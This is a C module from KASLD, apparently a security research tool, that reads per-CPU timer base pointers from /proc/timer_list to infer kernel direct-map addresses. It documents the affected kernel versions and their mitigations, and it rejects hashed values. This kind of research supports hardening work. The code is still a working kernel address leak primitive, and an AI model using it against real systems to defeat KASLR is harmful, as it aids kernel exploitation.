// This file is part of KASLD - https://github.com/bcoles/kasld
//
// Read per-CPU timer base pointers from /proc/timer_list '.base:' lines.
//
// kernel/time/timer_list.c prints the address of each per-CPU hrtimer clock
// base on a '.base:' line:
//
//   .base:       ffff88001234abcd
//
// This is a direct-map address pointing into per-CPU data; it bounds
// virt_page_offset_base.
//
// The line is printed with '%pK' before v6.15 and with '%p' from v6.15. What a
// reader gets from '%pK' depends on kptr_restrict:
//
//   0  the real address before v4.15, a hashed id from v4.15
//   1  the real address for a CAP_SYSLOG reader, 0 for any other
//   2  0
//
// '%p' is a hashed id at every setting and for every reader. A kernel booted
// with no_hash_pointers prints the real address wherever a hashed id is named
// here ('%pK' follows it from v5.18).
//
// A real clock base is pointer-aligned; a hashed id is a uniform-random word
// and need not be. Pointer hashing is all-or-nothing per boot, so a single
// misaligned '.base:' condemns the read — decline rather than emit a forged
// direct-map address. The kernel-VA-range check alone does NOT catch hashing on
// 32-bit, where the VAS floor is the wide lowest-vmsplit value (0x40000000) and
// a hashed word passes it; the alignment gate below closes that (as
// proc_net_sock_ptr does).
//
// Leak primitive:
//   Data leaked:      per-CPU timer base pointer (direct-map address)
//   Kernel subsystem: kernel/time/timer_list.c — /proc/timer_list
//   Data structure:   struct hrtimer_clock_base (per-CPU)
//   Address type:     virtual (direct-map)
//   Method:           parsed (proc text file)
//   Patched:          v6.15 (commit a52067c24ccf; '%pK' -> '%p')
//   Status:           hashed for every reader since v6.15
//   Access check:     root-only (mode 0400) since v4.15 (commit 8e7df2b5b7f2);
//                     was 0444 before. Then kptr_restrict, as above.
//   Source:
//   https://elixir.bootlin.com/linux/v6.14/source/kernel/time/timer_list.c
//
// Mitigations:
//   v4.15 closed the file to other users and hashed the value at
//   kptr_restrict=0, which left a root reader holding CAP_SYSLOG at
//   kptr_restrict=1. v6.15 hashes it for that reader too.
//
// References:
// https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=8e7df2b5b7f245c9bd11064712db5cb69044a362
// https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=ad67b74d2469d9b82aaa572d76474c95bc484d57
// https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=a52067c24ccf6ee4c85acffa0f155e9714f9adce
// ---
// <bcoles@gmail.com>

#define _GNU_SOURCE
#include "include/kasld/api.h"
#include "include/kasld/cli.h"
#include <errno.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

KASLD_EXPLAIN(
    "Reads per-CPU timer base pointers from /proc/timer_list '.base:' lines. "
    "Each is the address of an hrtimer clock base in the direct-map range, "
    "bounding virt_page_offset_base. Root-only (0400) since v4.15. From then "
    "until v6.15 the real address is printed for a CAP_SYSLOG reader at "
    "kptr_restrict=1; since v6.15 every reader gets a hashed id. A misaligned "
    "'.base:' is a hashed id, so the read is declined rather than trusted.");

KASLD_META("method:parsed\n"
           "phase:inference\n"
           "discloses:virtual\n"
           "source:files\n"
           "patch:v6.15\n");

/* Minimum alignment a real per-CPU struct hrtimer_clock_base pointer is
 * guaranteed to have: the struct holds pointers, so its address is at least
 * pointer-aligned. A hashed %p word clears this only 1-in-sizeof(void*) of the
 * time. Kept at that conservative floor so a real read is never mistaken for
 * hashed; the all-or-nothing decline over the many '.base:' lines does the
 * rest. */
#define TIMER_BASE_ALIGN sizeof(void *)

enum tb_class {
  TB_SKIP,      /* zero, or aligned non-kernel value */
  TB_CANDIDATE, /* aligned, in the direct-map / kernel VAS: a plausible pointer
                 */
  TB_HASHED     /* misaligned: a hashed %p id, not a real pointer */
};

/* Classify one parsed '.base:' value. Alignment is checked BEFORE the range
 * test, so a hashed id that lands inside the (wide, on 32-bit) kernel VAS is
 * still recognised as hashed rather than trusted as a direct-map address. */
static enum tb_class classify_timer_base(unsigned long val) {
  if (val == 0)
    return TB_SKIP;
  if (val & (TIMER_BASE_ALIGN - 1))
    return TB_HASHED;
  /* Direct-map range: PAGE_OFFSET to start of kernel text. On 32-bit or coupled
   * arches that window is empty (PAGE_OFFSET == VIRT_TEXT_PLAUSIBLE_MIN), so
   * the kernel-VAS fallback accepts any kernel VA. */
  if (kasld_addr_is_directmap(val) || kasld_addr_is_kernel_vas(val))
    return TB_CANDIDATE;
  return TB_SKIP;
}

int main(void) {
  const char *path = "/proc/timer_list";
  char line[512];
  int hashed = 0;
  unsigned long base = 0; /* first plausible '.base:' value */

  kasld_info("scanning %s for timer base addresses ...", path);

  FILE *f = kasld_fopen(path, "r");
  if (!f) {
    int e = errno;
    kasld_errno("fopen");
    return (e == EACCES || e == EPERM) ? KASLD_EXIT_NOPERM
                                       : KASLD_EXIT_UNAVAILABLE;
  }

  /* Scan EVERY '.base:' line, not just the first: a single misaligned value
   * proves the pointers are hashed and condemns the whole read. */
  while (fgets(line, sizeof(line), f)) {
    const char *bp = strstr(line, ".base:");
    if (!bp)
      continue;
    const char *p = bp + strlen(".base:");
    while (*p == ' ')
      p++;
    const char *endptr;
    unsigned long val;
    if (!kasld_addr_parse(p, 16, &val, &endptr) ||
        endptr - p < (ptrdiff_t)(sizeof(void *) * 2))
      continue;
    switch (classify_timer_base(val)) {
    case TB_HASHED:
      hashed = 1;
      break;
    case TB_CANDIDATE:
      if (base == 0)
        base = val;
      break;
    case TB_SKIP:
      break;
    }
  }

  fclose(f);

  if (hashed) {
    kasld_err("timer base pointers are hashed ids, not real addresses; boot "
              "no_hash_pointers or, before v6.15, read as CAP_SYSLOG under "
              "kptr_restrict=1 for the real values");
    return kasld_disp_mitigation("pointer_hashing",
                                 "timer base addresses print as hashed ids");
  }
  if (base == 0) {
    kasld_err("no timer base address found in %s", path);
    return 0;
  }

  /* The candidate test above deliberately accepts any kernel VA, because the
   * direct-map window is empty wherever the linear map and the text window
   * collide. That makes the region a range verdict rather than a fact — and a
   * timer base is per-CPU data, which for dynamic per-CPU chunks comes from
   * vmalloc, so provenance does not establish direct-map either. Take the tag
   * from kasld_addr_classify(), which reports the ambiguity instead of
   * asserting through it. */
  enum kasld_region region = kasld_addr_classify(base);
  if (region == REGION_UNKNOWN) {
    /* A pointer came back, so the leak is open and only its region is
     * undecided (see kasld_disp_inconclusive). */
    kasld_err("timer base 0x%016lx is not a kernel virtual address", base);
    return kasld_disp_inconclusive(
        "a timer base returned but no region admits it");
  }

  kasld_found("timer base address: 0x%016lx (%s)", base,
              kasld_region_wire(region));
  kasld_result_sample(KASLD_TYPE_VIRT, region, base, NULL, CONF_PARSED);

  return 0;
}
